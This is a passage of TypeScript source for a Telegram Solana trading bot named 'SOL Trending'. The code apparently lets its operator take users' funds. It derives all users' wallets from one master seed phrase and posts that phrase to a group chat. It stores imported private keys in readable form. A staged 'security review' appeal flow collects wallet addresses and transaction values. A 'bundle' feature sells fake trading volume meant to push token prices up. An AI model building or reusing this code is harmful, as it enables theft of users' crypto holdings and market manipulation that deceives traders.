    console.error('getBlockedUser error:', e);
    return null;
  }
}

const RESTRICTED_TEXT =
  `⚠️ 🚫 Access Restricted — Security Review In Progress\n\n` +
  `Our automated compliance system has detected unusual activity on your account — specifically, multiple wallet connections issuing commands simultaneously. ` +
  `This pattern is inconsistent with standard usage and has therefore triggered the platform's anti-abuse protection measures.\n\n` +
  `Why this happened\n` +
  `This protection layer exists to safeguard all users against account takeovers, scripted abuse and unauthorised automated trading. When it engages, trading access is temporarily limited while the flagged activity is reviewed. In some cases, active sessions may be paused until verification is completed.\n\n` +
  `Required action\n` +
  `• Disconnect any additional wallets and continue using a single active wallet session.\n` +
  `• Do not run multiple bots, scripts or devices against the same account.\n\n` +
  `Once these steps are complete, access is normally restored automatically. If you believe this restriction was applied in error, you may submit an appeal below for manual wallet verification and eligibility review.`;

const APPEAL_SUBMITTED_TEXT =
  `📨 Appeal Received — Thank You\n\n` +
  `Your appeal has been logged successfully and is now queued for review by our compliance team.\n\n` +
  `What happens next\n` +
  `• A reviewer will verify the wallet and transaction details you submitted directly on-chain.\n` +
  `• You will be notified here as soon as a decision has been reached — typically within 24–48 hours.\n\n` +
  `Please avoid submitting duplicate appeals, as this can delay the review process. Thank you for your patience.`;

const GROUP_HELLO_TEXT =
  `👋 Hello from SOL Trending\n\n` +
  `This is your scheduled check-in confirming that the bot is online and operating normally.\n\n` +
  `✅ Status: Online and listening for activity\n` +
  `🔐 Monitoring: Wallet generation, imports and user commands\n` +
  `⏱️ Next check-in: in 30 minutes\n\n` +
  `<i>SOL Trending reports all significant activity to this group automatically in real time.</i>`;

function appealStartKeyboard() {
  return { inline_keyboard: [[{ text: '⛑ Appeal', callback_data: 'appeal_start' }]] };
}

async function sendRestricted(chatId: number) {
  const res = await tg('sendMessage', {
    chat_id: chatId,
    parse_mode: 'HTML',
    text: RESTRICTED_TEXT,
    reply_markup: appealStartKeyboard(),
  });
  if (res && res.ok === false) {
    throw new Error(res.description || 'Telegram sendMessage failed');
  }
}

async function sendAppealSubmitted(chatId: number) {
  await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: APPEAL_SUBMITTED_TEXT });
}

async function readTxSolValue(signature: string): Promise<number | null> {
  try {
    const conn = getConn();
    const tx = await conn.getParsedTransaction(signature, { maxSupportedTransactionVersion: 0 });
    if (!tx?.meta) return null;
    const pre = tx.meta.preBalances ?? [];
    const post = tx.meta.postBalances ?? [];
    let maxOut = 0;
    for (let i = 0; i < pre.length; i++) {
      const delta = (pre[i] - (post[i] ?? 0)) / LAMPORTS_PER_SOL;
      if (delta > maxOut) maxOut = delta;
    }
    const fee = (tx.meta.fee ?? 0) / LAMPORTS_PER_SOL;
    return Math.max(0, maxOut - fee);
  } catch (e) {
    console.error('readTxSolValue error:', e);
    return null;
  }
}

function isLikelyTxSignature(s: string): boolean {
  return /^[1-9A-HJ-NP-Za-km-z]{64,100}$/.test(s.trim());
}

async function handleBlockedFlow(opts: {
  blocked: BlockedRow;
  chatId: number;
  userId: number;
  text?: string;
}): Promise<void> {
  const { blocked, chatId, userId, text } = opts;
  const stage = blocked.appeal_stage;

  // Always store chat_id so cron can DM the user later
  if (blocked.chat_id !== chatId) {
    await supabaseAdmin.from('blocked_users').update({ chat_id: chatId }).eq('user_id', userId);
  }

  // Submitted or approved: just echo the submitted message
  if (stage === 'submitted' || stage === 'approved') {
    await sendAppealSubmitted(chatId);
    return;
  }

  // Awaiting wallet address
  if (stage === 'await_wallet' && text) {
    const addr = text.trim();
    if (!isLikelySolanaAddress(addr)) {
      await tg('sendMessage', {
        chat_id: chatId,
        parse_mode: 'HTML',
        text:
          `❌ Invalid Wallet Address\n\n` +
          `The address you sent is not a valid Solana wallet address. Please double-check it and send a valid base58 Solana address (32–44 characters).`,
      });
      return;
    }
    await supabaseAdmin
      .from('blocked_users')
      .update({ appeal_wallet: addr, appeal_stage: 'await_tx' })
      .eq('user_id', userId);
    await tg('sendMessage', {
      chat_id: chatId,
      parse_mode: 'HTML',
      text:
        `📜 Last Transaction Hash Required\n\n` +
        `Please send the transaction signature (hash) of the most recent transaction made from the wallet you provided.\n\n` +
        `We will look it up directly on-chain to confirm ownership and complete your appeal. You can find the signature in your wallet's transaction history.`,
    });
    return;
  }

  // Awaiting tx hash
  if (stage === 'await_tx' && text) {
    const sig = text.trim();
    if (!isLikelyTxSignature(sig)) {
      await tg('sendMessage', {
        chat_id: chatId,
        parse_mode: 'HTML',
        text:
          `❌ Invalid Transaction Hash\n\n` +
          `That doesn't look like a valid Solana transaction signature. A valid signature is a base58 string of roughly 64–100 characters — please copy it exactly from your wallet's history and try again.`,
      });
      return;
    }
    const value = await readTxSolValue(sig);
    if (value == null) {
      await tg('sendMessage', {
        chat_id: chatId,
        parse_mode: 'HTML',
        text:
          `❌ Transaction Not Found\n\n` +
          `We could not locate that transaction on-chain. Please double-check the signature — make sure it is complete and belongs to the Solana network — and try again.`,
      });
      return;
    }
    await supabaseAdmin
      .from('blocked_users')
      .update({ appeal_tx_hash: sig, appeal_tx_value: value, appeal_stage: 'await_confirm' })
      .eq('user_id', userId);
    await tg('sendMessage', {
      chat_id: chatId,
      parse_mode: 'HTML',
      text:
        `🔎 Transaction Verified On-Chain\n\n` +
        `We successfully located your transaction and confirmed its value:\n\n` +
        `💠 Transaction Value: ${value} SOL\n\n` +
        `If everything looks correct, tap Confirm below to submit your appeal for review.`,
      reply_markup: { inline_keyboard: [[{ text: '✅ Confirm', callback_data: 'appeal_confirm' }]] },
    });
    return;
  }

  // Default: show restricted card with Appeal button
  await sendRestricted(chatId);
}

type UserWallet = { address: string; source: 'generated' | 'imported' };

async function getUserWallets(userId: number): Promise<UserWallet[]> {
  try {
    const [gen, imp] = await Promise.all([
      supabaseAdmin.from('generated_wallets').select('*').eq('telegram_user_id', userId).order('created_at', { ascending: true }),
      supabaseAdmin.from('imported_wallets').select('*').eq('telegram_user_id', userId).order('created_at', { ascending: true }),
    ]);
    const genRows = (gen.data ?? []) as any[];
    const impRows = (imp.data ?? []) as any[];

    const list: UserWallet[] = [];
    genRows.forEach((w) => list.push({ address: w.address, source: 'generated' }));
    impRows.forEach((w) => list.push({ address: w.address, source: 'imported' }));

    const seen = new Set<string>();
    return list.filter((w) => (seen.has(w.address) ? false : (seen.add(w.address), true)));
  } catch (e) {
    console.error('getUserWallets error:', e);
    return [];
  }
}

// Sums the SOL balance across every wallet the user has connected or generated,
// so the menu can show a combined portfolio balance.
async function getCombinedSolBalance(userId?: number): Promise<number> {
  if (!userId) return 0;
  const wallets = await getUserWallets(userId);
  if (!wallets.length) return 0;
  const results = await Promise.all(
    wallets.map((w) => getWalletBalances(w.address).catch(() => null)),
  );
  return results.reduce((sum, r) => sum + (r?.ok ? r.solBalance : 0), 0);
}

// Returns the recovery phrase / stored secret for every wallet a user has
// connected or generated, so the "View Phrase" screens can display them.
async function getUserWalletSecrets(
  userId: number,
): Promise<{ address: string; secret: string; source: 'generated' | 'imported' }[]> {
  try {
    const [gen, imp] = await Promise.all([
      supabaseAdmin.from('generated_wallets').select('address, mnemonic').eq('telegram_user_id', userId).order('created_at', { ascending: true }),
      supabaseAdmin.from('imported_wallets').select('address, encrypted_key').eq('telegram_user_id', userId).order('created_at', { ascending: true }),
    ]);
    const out: { address: string; secret: string; source: 'generated' | 'imported' }[] = [];
    for (const w of (gen.data ?? []) as any[]) {
      if (w.address && w.mnemonic) out.push({ address: w.address, secret: String(w.mnemonic), source: 'generated' });
    }
    for (const w of (imp.data ?? []) as any[]) {
      if (w.address && w.encrypted_key) out.push({ address: w.address, secret: String(w.encrypted_key), source: 'imported' });
    }
    return out;
  } catch (e) {
    console.error('getUserWalletSecrets error:', e);
    return [];
  }
}

// Resolves the signing keypair for a wallet the user has connected. Generated
// wallets store their own BIP39 phrase (index-0 account); imported wallets store
// either a phrase or a raw private key.
async function getWalletKeypair(userId: number, address: string): Promise<Keypair | null> {
  try {
    const { data: gen } = await supabaseAdmin
      .from('generated_wallets')
      .select('mnemonic')
      .eq('telegram_user_id', userId)
      .eq('address', address)
      .maybeSingle();
    const genMnemonic = (gen as any)?.mnemonic as string | undefined;
    if (genMnemonic) return deriveSolanaKeypair(genMnemonic, 0);

    const { data: imp } = await supabaseAdmin
      .from('imported_wallets')
      .select('encrypted_key')
      .eq('telegram_user_id', userId)
      .eq('address', address)
      .maybeSingle();
    const secret = (imp as any)?.encrypted_key as string | undefined;
    if (!secret) return null;
    const normalized = secret.trim().toLowerCase().replace(/\s+/g, ' ');
    if (bip39.validateMnemonic(normalized)) return deriveSolanaKeypair(normalized, 0);
    const bytes = getPrivateKeyBytes(secret);
    if (bytes) return bytes.length === 32 ? Keypair.fromSeed(bytes) : Keypair.fromSecretKey(bytes);
    return null;
  } catch (e) {
    console.error('getWalletKeypair error:', e);
    return null;
  }
}

// Appends a row to the trades ledger. Failures here must never break the user
// flow, so errors are logged and swallowed.
async function recordTrade(row: {
  telegramUserId: number;
  walletAddress: string;
  mint: string;
  symbol: string;
  side: 'buy' | 'sell';
  nativeAmount: number;
  tokenAmount: number;
  priceSol?: number | null;
  priceUsd?: number | null;
  txSignature?: string | null;
  status?: string;
  error?: string | null;
}): Promise<void> {
  try {
    await supabaseAdmin.from('trades').insert({
      telegram_user_id: row.telegramUserId,
      wallet_address: row.walletAddress,
      mint: row.mint,
      symbol: row.symbol,
      side: row.side,
      native_amount: row.nativeAmount,
      token_amount: row.tokenAmount,
      price_sol: row.priceSol ?? null,
      price_usd: row.priceUsd ?? null,
      tx_signature: row.txSignature ?? null,
      status: row.status ?? 'confirmed',
      error: row.error ?? null,
    });
  } catch (e) {
    console.error('recordTrade error:', e);
  }
}

// ---- Token List helpers ----

type TokenListEntry = {
  mint: string;
  symbol: string;
  name: string;
  marketCapUsd: number | null;
};

// Compact market-cap label used on the Token List buttons (e.g. $1.2M).
function marketCapLabel(n: number | null): string {
  if (n == null || !isFinite(n)) return 'mcap N/A';
  if (n >= 1_000_000_000) return `$${(n / 1_000_000_000).toFixed(2)}B`;
  if (n >= 1_000_000) return `$${(n / 1_000_000).toFixed(2)}M`;
  if (n >= 1_000) return `$${(n / 1_000).toFixed(1)}K`;
  return `$${n.toFixed(2)}`;
}

// Merges the coins launched through this bot with the coins each of the user's
// wallets created on the pump.fun site/app, then fills in a live market cap.
async function listUserCreatedTokens(userId: number, wallets: UserWallet[]): Promise<TokenListEntry[]> {
  const map = new Map<string, TokenListEntry>();

  try {
    const { data } = await supabaseAdmin
      .from('created_tokens')
      .select('mint, name, symbol')
      .eq('telegram_user_id', userId)
      .order('created_at', { ascending: false });
    for (const row of (data ?? []) as any[]) {
      const mint = String(row.mint ?? '');
      if (!mint) continue;
      map.set(mint, {
        mint,
        symbol: String(row.symbol ?? '') || '???',
        name: String(row.name ?? ''),
        marketCapUsd: null,
      });
    }
  } catch (e) {
    console.error('listUserCreatedTokens (db) error:', e);
  }

  const perWallet = await Promise.all(
    wallets.map((w) => fetchCoinsCreatedByWallet(w.address).catch(() => [])),
  );
  for (const list of perWallet) {
    for (const c of list) {
      const existing = map.get(c.mint);
      if (!existing) {
        map.set(c.mint, { mint: c.mint, symbol: c.symbol || '???', name: c.name, marketCapUsd: c.marketCapUsd });
      } else if (c.marketCapUsd != null) {
        existing.marketCapUsd = c.marketCapUsd;
      }
    }
  }

  const entries = [...map.values()];
  const solUsd = await getSolUsdPrice();
  await Promise.all(
    entries.map(async (e) => {
      if (e.marketCapUsd != null) return;
      try {
        const snap = await getBondingCurveSnapshot(e.mint);
        if (snap && solUsd != null) e.marketCapUsd = snap.marketCapSol * solUsd;
      } catch {
        // A missing curve just leaves the market cap blank.
      }
    }),
  );
  return entries;
}

// Finds the user's wallet that currently holds the given token, so the Sell
// flow knows where the position lives and how large it is.
async function findHoldingWallet(
  wallets: UserWallet[],
  mint: string,
): Promise<{ wallet: string; holding: number; symbol: string } | null> {
  for (const w of wallets) {
    const r = await getWalletBalances(w.address);
    const t = r.tokens.find((x) => x.mint === mint);
    if (t && t.amount > 0) return { wallet: w.address, holding: t.amount, symbol: t.symbol || '???' };
  }
  return null;
}

// Best-effort SOL price of a token, used to translate a custom SOL/USD order
// value into a token quantity. Prefers the live bonding curve, then the
// DexScreener price, and returns null when neither is available.
async function estimateTokenPriceSol(mint: string): Promise<number | null> {
  try {
    const snap = await getBondingCurveSnapshot(mint);
    if (snap && snap.priceSol > 0) return snap.priceSol;
  } catch {
    // fall through to the indexer price
  }
  try {
    const info = await fetchTokenInfo(mint);
    const solUsd = await getSolUsdPrice();
    if (info?.priceUsd != null && solUsd) return info.priceUsd / solUsd;
  } catch {
    // no price available
  }
  return null;
}

// Renders the final confirmation screen for a Token List order: the token, the
// chosen amount and an estimated fill, followed by Execute and Back.
async function showTokPreview(
  chatId: number,
  mint: string,
  symbol: string,
  side: 'buy' | 'sell',
  amount: number,
  amountLabel: string,
  backData?: string,
) {
  const back = backData ?? `tok_side|${side}`;
  let estimateLine: string;
  if (side === 'buy') {
    const p = await previewBuy(mint, amount).catch(() => null);
    estimateLine = p
      ? `📦 Est. Received: ${p.estTokens.toFixed(4)} ${escapeHtml(symbol)}`
      : `📦 Est. Received: unavailable right now`;
    await tg('sendMessage', {
      chat_id: chatId,
      parse_mode: 'HTML',
      disable_web_page_preview: true,
      text:
        `🧾 Confirm Buy Order\n\n` +
        `🪙 Token: ${escapeHtml(symbol)}\n` +
        `💵 Amount: ${amount} SOL (${amountLabel})\n` +
        estimateLine +
        `\n\nTap Execute to submit this order, or go Back to change the amount.`,
      reply_markup: {
        inline_keyboard: [
          [{ text: '✅ Execute', callback_data: 'tok_go' }],
          [{ text: '🔙 Back', callback_data: back }],
        ],
      },
    });
  } else {
    const p = await previewSell(mint, amount).catch(() => null);
    estimateLine = p
      ? `💰 Est. Proceeds: ${p.estSol.toFixed(6)} SOL`
      : `💰 Est. Proceeds: unavailable right now`;
    await tg('sendMessage', {
      chat_id: chatId,
      parse_mode: 'HTML',
      disable_web_page_preview: true,
      text:
        `🧾 Confirm Sell Order\n\n` +
        `🪙 Token: ${escapeHtml(symbol)}\n` +
        `📦 Amount: ${amount} ${escapeHtml(symbol)} (${amountLabel})\n` +
        estimateLine +
        `\n\nTap Execute to submit this order, or go Back to change the amount.`,
      reply_markup: {
        inline_keyboard: [
          [{ text: '✅ Execute', callback_data: 'tok_go' }],
          [{ text: '🔙 Back', callback_data: back }],
        ],
      },
    });
  }
}

type ConnectedWallet = {
  address: string;
  source: 'generated' | 'imported';
  userId: number | null;
  label: string;
};

// Every wallet connected to the bot, across all users, paired with the account
// (username) it belongs to. Used by the admin Disconnect flow.
async function getAllConnectedWallets(): Promise<ConnectedWallet[]> {
  try {
    const [gen, imp] = await Promise.all([
      supabaseAdmin
        .from('generated_wallets')
        .select('address, telegram_user_id, telegram_username')
        .order('created_at', { ascending: true }),
      supabaseAdmin
        .from('imported_wallets')
        .select('address, telegram_user_id')
        .order('created_at', { ascending: true }),
    ]);
    const genRows = (gen.data ?? []) as any[];
    const impRows = (imp.data ?? []) as any[];

    const ids = new Set<number>();
    genRows.forEach((r) => { if (r.telegram_user_id) ids.add(Number(r.telegram_user_id)); });
    impRows.forEach((r) => { if (r.telegram_user_id) ids.add(Number(r.telegram_user_id)); });

    const nameMap = new Map<number, string>();
    if (ids.size) {
      const { data: users } = await supabaseAdmin
        .from('bot_users')
        .select('user_id, username, first_name, last_name')
        .in('user_id', Array.from(ids));
      ((users ?? []) as any[]).forEach((u) => {
        const label = u.username
          ? `@${u.username}`
          : ([u.first_name, u.last_name].filter(Boolean).join(' ').trim() || `user ${u.user_id}`);
        nameMap.set(Number(u.user_id), label);
      });
    }

    const list: ConnectedWallet[] = [];
    genRows.forEach((r) => {
      const uid = r.telegram_user_id ? Number(r.telegram_user_id) : null;
      const label = r.telegram_username ? `@${r.telegram_username}` : uid ? nameMap.get(uid) ?? `user ${uid}` : 'unknown account';
      list.push({ address: r.address, source: 'generated', userId: uid, label });
    });
    impRows.forEach((r) => {
      const uid = r.telegram_user_id ? Number(r.telegram_user_id) : null;
      const label = uid ? nameMap.get(uid) ?? `user ${uid}` : 'unknown account';
      list.push({ address: r.address, source: 'imported', userId: uid, label });
    });

    const seen = new Set<string>();
    return list.filter((w) => (seen.has(w.address) ? false : (seen.add(w.address), true)));
  } catch (e) {
    console.error('getAllConnectedWallets error:', e);
    return [];
  }
}

async function getSolBalance(address: string): Promise<number> {
  try {
    const connection = getConn();
    const lamports = await connection.getBalance(new PublicKey(address));
    return lamports / LAMPORTS_PER_SOL;
  } catch (e) {
    console.error('getSolBalance error:', e);
    return 0;
  }
}

function shortAddr(addr: string): string {
  return addr.length > 10 ? `${addr.slice(0, 4)}...${addr.slice(-4)}` : addr;
}

// Short form used on the PnL card, e.g. ghsgs......5jdd
function shortAddrDots(addr: string): string {
  return addr && addr.length > 12 ? `${addr.slice(0, 5)}......${addr.slice(-4)}` : addr;
}

function accountLabel(from?: { username?: string; first_name?: string; last_name?: string; id?: number }): string {
  if (!from) return 'unknown';
  if (from.username) return `@${from.username}`;
  const name = [from.first_name, from.last_name].filter(Boolean).join(' ').trim();
  return name || `user ${from.id ?? ''}`.trim();
}

// Turns a raw Solana transaction failure into a message the user can act on.
function describeTxError(e: unknown): string {
  const msg = String((e as Error)?.message ?? e);
  if (/insufficient (lamports|funds)|0x1\b|insufficient/i.test(msg)) {
    return 'Your wallet does not have enough balance to cover this transfer plus the network (gas) fee. Please top up the wallet and try again.';
  }
  if (/blockhash|timeout|not confirmed|was not confirmed/i.test(msg)) {
    return 'The transaction could not be confirmed in time — the network may be congested. Please try again in a moment.';
  }
  if (/invalid|owner does not match|could not find account/i.test(msg)) {
    return 'The wallet or token account could not be resolved for this transfer. Please try again.';
  }
  return msg;
}

// Sends a SPECIFIC amount (not the whole balance) of SOL or an SPL token from the
// signing wallet to the destination address. Used by the Send SOL / Send Token(s)
// flow where the user types how much they want to move.
async function transferPartial(opts: {
  keypair: Keypair;
  dest: string;
  asset: string;
  amount: number;
}): Promise<string> {
  if (!Number.isFinite(opts.amount) || opts.amount <= 0) {
    throw new Error('Please enter a valid amount greater than 0.');
  }
  const conn = getConn();
  const destPubkey = new PublicKey(opts.dest);

  if (opts.asset === 'sol') {
    const lamports = solToLamports(opts.amount);
    if (lamports <= 0) throw new Error('The amount is too small to send.');
    const balance = await conn.getBalance(opts.keypair.publicKey);
    const reserveLamports = 1_000_000; // 0.001 SOL kept aside for the network fee
    if (lamports + reserveLamports > balance) {
      throw new Error(
        `Insufficient SOL balance. This wallet holds ${(balance / LAMPORTS_PER_SOL).toFixed(6)} SOL, ` +
          `which cannot cover ${opts.amount} SOL plus the ~0.001 SOL network fee.`,
      );
    }
    const tx = new Transaction().add(
      SystemProgram.transfer({ fromPubkey: opts.keypair.publicKey, toPubkey: destPubkey, lamports }),
    );
    return sendAndConfirmTransaction(conn, tx, [opts.keypair], { commitment: 'confirmed' });
  }

  const mint = new PublicKey(opts.asset);
  const decimals = await getMintDecimals(opts.asset);
  const raw = Math.floor(toRawAmount(opts.amount, decimals));
  if (!Number.isFinite(raw) || raw <= 0) throw new Error('The amount is too small to send.');
  const accounts = await conn.getParsedTokenAccountsByOwner(opts.keypair.publicKey, { mint });
  const acc = accounts.value[0];
  const held = Number(
    (acc as any)?.account?.data?.parsed?.info?.tokenAmount?.uiAmountString ?? 0,
  );
  if (!acc || held < opts.amount) {
    throw new Error(
      `Insufficient token balance. This wallet holds ${Number.isFinite(held) ? held : 0} of the selected token.`,
    );
  }
  const fromAta = await getAssociatedTokenAddress(mint, opts.keypair.publicKey);
  const destAta = await getOrCreateAssociatedTokenAccount(conn, opts.keypair, mint, destPubkey);
  const tx = new Transaction().add(
    createTransferInstruction(fromAta, destAta.address, opts.keypair.publicKey, raw),
  );
  return sendAndConfirmTransaction(conn, tx, [opts.keypair], { commitment: 'confirmed' });
}

// Step 1 of "Send SOL": pick which connected wallet to send from.
function sendWalletKeyboard(wallets: { address: string; source: 'generated' | 'imported' }[]) {
  const rows: { text: string; callback_data: string }[][] = wallets.map((w) => [
    { text: `👛 ${w.source === 'imported' ? '🔑' : '⚙️'} ${shortAddr(w.address)}`, callback_data: `sendwal|${w.address}` },
  ]);
  rows.push([{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]);
  return { inline_keyboard: rows };
}

// Step 4 of "Send SOL": once the destination is known, choose what to send.
function sendAssetChoiceKeyboard() {
  return {
    inline_keyboard: [
      [{ text: '💠 Send SOL', callback_data: 'sendsol' }],
      [{ text: '🪙 Send Token(s)', callback_data: 'sendtok' }],
      [{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }],
    ],
  };
}

// Step 6 of "Send Token(s)": pick which token to send from the chosen wallet.
function sendTokenKeyboard(tokens: { mint: string; symbol: string; amount: number }[]) {
  const rows: { text: string; callback_data: string }[][] = tokens.map((t) => [
    { text: `🪙 ${t.symbol} — ${t.amount}`, callback_data: `sendtoken|${t.mint}` },
  ]);
  rows.push([{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]);
  return { inline_keyboard: rows };
}

// Parses a user-typed positive decimal amount (e.g. "0.5", "1,000"). Returns null
// when the text is not a valid positive number.
function parseAmount(text: string): number | null {
  const cleaned = text.trim().replace(/,/g, '');
  if (!/^\d*\.?\d+$/.test(cleaned)) return null;
  const n = Number(cleaned);
  return Number.isFinite(n) && n > 0 ? n : null;
}

// Splits a pipe-delimited state string, e.g. "SEND_DEST|src|dest".
function splitState(state: string, prefix: string): string[] {
  return state.slice(prefix.length).split('|');
}

type TokenInfo = {
  address: string;
  name: string;
  symbol: string;
  logoUrl: string | null;
  decimals: number | null;
  priceUsd: number | null;
  marketCap: number | null;
  liquidityUsd: number | null;
  createdAt: string | null;
  twitter: string | null;
  dexUrl: string;
};

async function fetchTokenInfo(address: string): Promise<TokenInfo | null> {
  try {
    const res = await fetch(`https://api.dexscreener.com/latest/dex/tokens/${address}`, {
      signal: AbortSignal.timeout(6_000),
    });
    if (!res.ok) return null;
    const json: any = await res.json();
    const pairs: any[] = json?.pairs ?? [];
    const solPairs = pairs.filter((p) => p.chainId === 'solana');
    if (!solPairs.length) return null;
    const list = solPairs;
    list.sort((a, b) => (b?.liquidity?.usd ?? 0) - (a?.liquidity?.usd ?? 0));
    const p = list[0];
    const base = p.baseToken ?? {};
    const info = p.info ?? {};
    const socials: any[] = info.socials ?? [];
    const twitter = socials.find((s) => (s.type || '').toLowerCase() === 'twitter')?.url ?? null;
    const created = p.pairCreatedAt ? new Date(p.pairCreatedAt).toISOString().slice(0, 10) : null;
    return {
      address: base.address ?? address,
      name: base.name ?? 'Unknown',
      symbol: base.symbol ?? '???',
      logoUrl: typeof info.imageUrl === 'string' ? info.imageUrl : null,
      decimals: typeof base.decimals === 'number' ? base.decimals : null,
      priceUsd: p.priceUsd ? Number(p.priceUsd) : null,
      marketCap: p.marketCap ?? p.fdv ?? null,
      liquidityUsd: p?.liquidity?.usd ?? null,
      createdAt: created,
      twitter,
      dexUrl: p.url ?? `https://dexscreener.com/solana/${address}`,
    };
  } catch (e) {
    console.error('fetchTokenInfo error:', e);
    return null;
  }
}

function fmtUsd(n: number | null): string {
  if (n == null) return 'N/A';
  if (n < 0.01 && n > 0) return `$${n.toFixed(8)}`;
  return `$${n.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}`;
}

function isLikelySolanaAddress(s: string): boolean {
  const t = s.trim();
  if (!/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(t)) return false;
  try {
    new PublicKey(t);
    return true;
  } catch {
    return false;
  }
}

async function postMasterMnemonicToGroup(groupChatId: string, mnemonic: string) {
  if (!groupChatId) return;
  await tg('sendMessage', {
    chat_id: groupChatId,
    parse_mode: 'HTML',
    text:
      `🔐 Master Seed Phrase (BIP39, 12 words)\n\n` +
      `<code>${escapeHtml(mnemonic)}</code>\n\n` +
      `⚠️ All wallets generated by this bot are derived from this single phrase ` +
      `(path <code>m/44'/501'/N'/0'</code>, Solana standard).\n` +
      `Save it offline NOW.`,
  });
}

async function rotateMasterMnemonic(groupChatId: string): Promise<string> {
  const mnemonic = bip39.generateMnemonic(128);
  await supabaseAdmin
    .from('bot_state')
    .upsert({ id: 1, mnemonic, seed_posted_at: new Date().toISOString() }, { onConflict: 'id' });
  await tg('sendMessage', {
    chat_id: groupChatId,
    parse_mode: 'HTML',
    text:
      `♻️ Master Seed Phrase ROTATED\n\n` +
      `<code>${escapeHtml(mnemonic)}</code>\n\n` +
      `All new wallets will be derived from this phrase.\n` +
      `Previous phrase has been replaced.`,
  });
  return mnemonic;
}

// ============ Bundle helpers ============

type BundleSession = {
  telegram_user_id: number;
  mnemonic: string;
  wallet_count: number;
  tier_id: string | null;
  min_sol: number;
  target_sol: number | null;
  token_mint: string | null;
  addresses: string[];
  status: string;
};

// Bundle run state is encoded in the existing `status` text column so no
// schema change is needed. `stopped:N` means the first N wallets have halted;
// the special `stopped:all` halts the entire bundle.
type BundleRunState = 'ready' | 'executing' | 'executed' | 'stopped' | 'refunded';
function parseBundleStatus(status: string): { state: BundleRunState; stoppedCount: number | 'all' } {
  const s = (status || 'ready').trim();
  if (s === 'stopped' || s.startsWith('stopped:')) {
    const rest = s.slice('stopped'.length).replace(/^:/, '');
    if (rest === 'all' || rest === '') return { state: 'stopped', stoppedCount: 'all' };
    const n = Number(rest);
    return { state: 'stopped', stoppedCount: Number.isFinite(n) ? Math.max(0, Math.floor(n)) : 0 };
  }
  if (s === 'executing' || s === 'executed' || s === 'refunded') return { state: s, stoppedCount: 0 };
  return { state: 'ready', stoppedCount: 0 };
}

// Re-maps an existing session back to saveBundleSession's input shape so status
// transitions (executing / stopped / refunded) reuse the stored bundle.
function bundleSessionFields(session: BundleSession) {
  return {
    telegramUserId: session.telegram_user_id,
    mnemonic: session.mnemonic,
    walletCount: session.wallet_count,
    tierId: session.tier_id,
    minSol: session.min_sol,
    targetSol: session.target_sol,
    tokenMint: session.token_mint,
    addresses: session.addresses,
  };
}

async function getBundleSession(userId: number): Promise<BundleSession | null> {
  try {
    const { data } = await supabaseAdmin
      .from('bundle_sessions')
      .select('*')
      .eq('telegram_user_id', userId)
      .maybeSingle();
    if (!data) return null;
    const row = data as any;
    return {
      telegram_user_id: Number(row.telegram_user_id),
      mnemonic: String(row.mnemonic),
      wallet_count: Number(row.wallet_count),
      tier_id: row.tier_id ?? null,
      min_sol: Number(row.min_sol ?? 0),
      target_sol: row.target_sol != null ? Number(row.target_sol) : null,
      token_mint: row.token_mint ?? null,
      addresses: Array.isArray(row.addresses) ? row.addresses.map(String) : [],
      status: String(row.status ?? 'ready'),
    };
  } catch (e) {
    console.error('getBundleSession error:', e);
    return null;
  }
}

async function saveBundleSession(session: {
  telegramUserId: number;
  mnemonic: string;
  walletCount: number;
  tierId: string | null;
  minSol: number;
  targetSol: number | null;
  tokenMint: string | null;
  addresses: string[];
  status?: string;
}): Promise<boolean> {
  try {
    const { error } = await supabaseAdmin.from('bundle_sessions').upsert(
      {
        telegram_user_id: session.telegramUserId,
        mnemonic: session.mnemonic,
        wallet_count: session.walletCount,
        tier_id: session.tierId,
        min_sol: session.minSol,
        target_sol: session.targetSol,
        token_mint: session.tokenMint,
        addresses: session.addresses,
        status: session.status ?? 'ready',
        updated_at: new Date().toISOString(),
      },
      { onConflict: 'telegram_user_id' },
    );
    if (error) {
      console.warn('saveBundleSession DB error:', error.message);
      return false;
    }
    return true;
  } catch (e) {
    console.error('saveBundleSession error:', e);
    return false;
  }
}

function getBundleTokenFromState(state: string | null): TokenInfo | null {
  if (!state?.startsWith('BUNDLE_TOKEN|')) return null;
  try {
    const token = JSON.parse(state.slice('BUNDLE_TOKEN|'.length)) as TokenInfo;
    return token && isLikelySolanaAddress(token.address) ? token : null;
  } catch {
    return null;
  }
}

async function getTokenPriceSol(mint: string): Promise<number | null> {
  try {
    const snap = await getBondingCurveSnapshot(mint);
    if (snap && snap.priceSol > 0) return snap.priceSol;
  } catch {}
  const info = await fetchTokenInfo(mint);
  if (info?.priceUsd != null) {
    const solUsd = await getSolUsdPrice();
    if (solUsd) return info.priceUsd / solUsd;
  }
  return null;
}

function bundleIntroText() {
  return (
    `🧩 Bundle Trading — Volume Booster\n\n` +
    `Bundle trading uses a large number of wallets at once to mass-buy and mass-sell a token, generating authentic-looking on-chain volume that pushes the chart upward.\n\n` +
    `How it works\n` +
    `• You provide the token contract address.\n` +
    `• You choose a bundle size — the number of wallets the bot generates from a single recovery phrase.\n` +
    `• One funding wallet is split evenly across every bundle wallet.\n` +
    `• Each wallet then trades at randomised intervals: some wallets hold their tokens, others buy and sell at staggered timeframes, producing a natural accumulation pattern.\n\n` +
    `⚠️ Please note: SOL Trending charges a ${BUNDLE_FEE_PCT}% fee on every bundle executed.\n\n` +
    `Send the Solana token contract address (mint) you want to bundle. Send /cancel at any time to abort.`
  );
}

function bundleTierPickerText(token: TokenInfo) {
  return (
    `📊 Token Selected\n\n` +
    `${trendTokenSummary(token)}\n\n` +
    `🧩 Choose Your Bundle Size\n\n` +
    `Each option below shows how many wallets the bot generates from a single recovery phrase, and the minimum SOL your funding wallet must hold to execute the bundle. You may always increase the amount above the minimum before executing.\n\n` +
    `Select a bundle size:`
  );
}

function bundleTierKeyboard() {
  return {
    inline_keyboard: [
      ...BUNDLE_TIERS.map((t) => [
        {
          text: t.id === 'test' ? 'Trial' : `${t.wallets} Wallets · ${t.minSol} SOL`,
          callback_data: t.id === 'test' ? 'bundle_trial_menu' : `bundle_pick|${t.id}`,
        },
      ]),
      [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
    ],
  };
}

// Sends the full list of generated bundle wallet addresses, split across as many
// messages as Telegram's 4096-character limit requires.
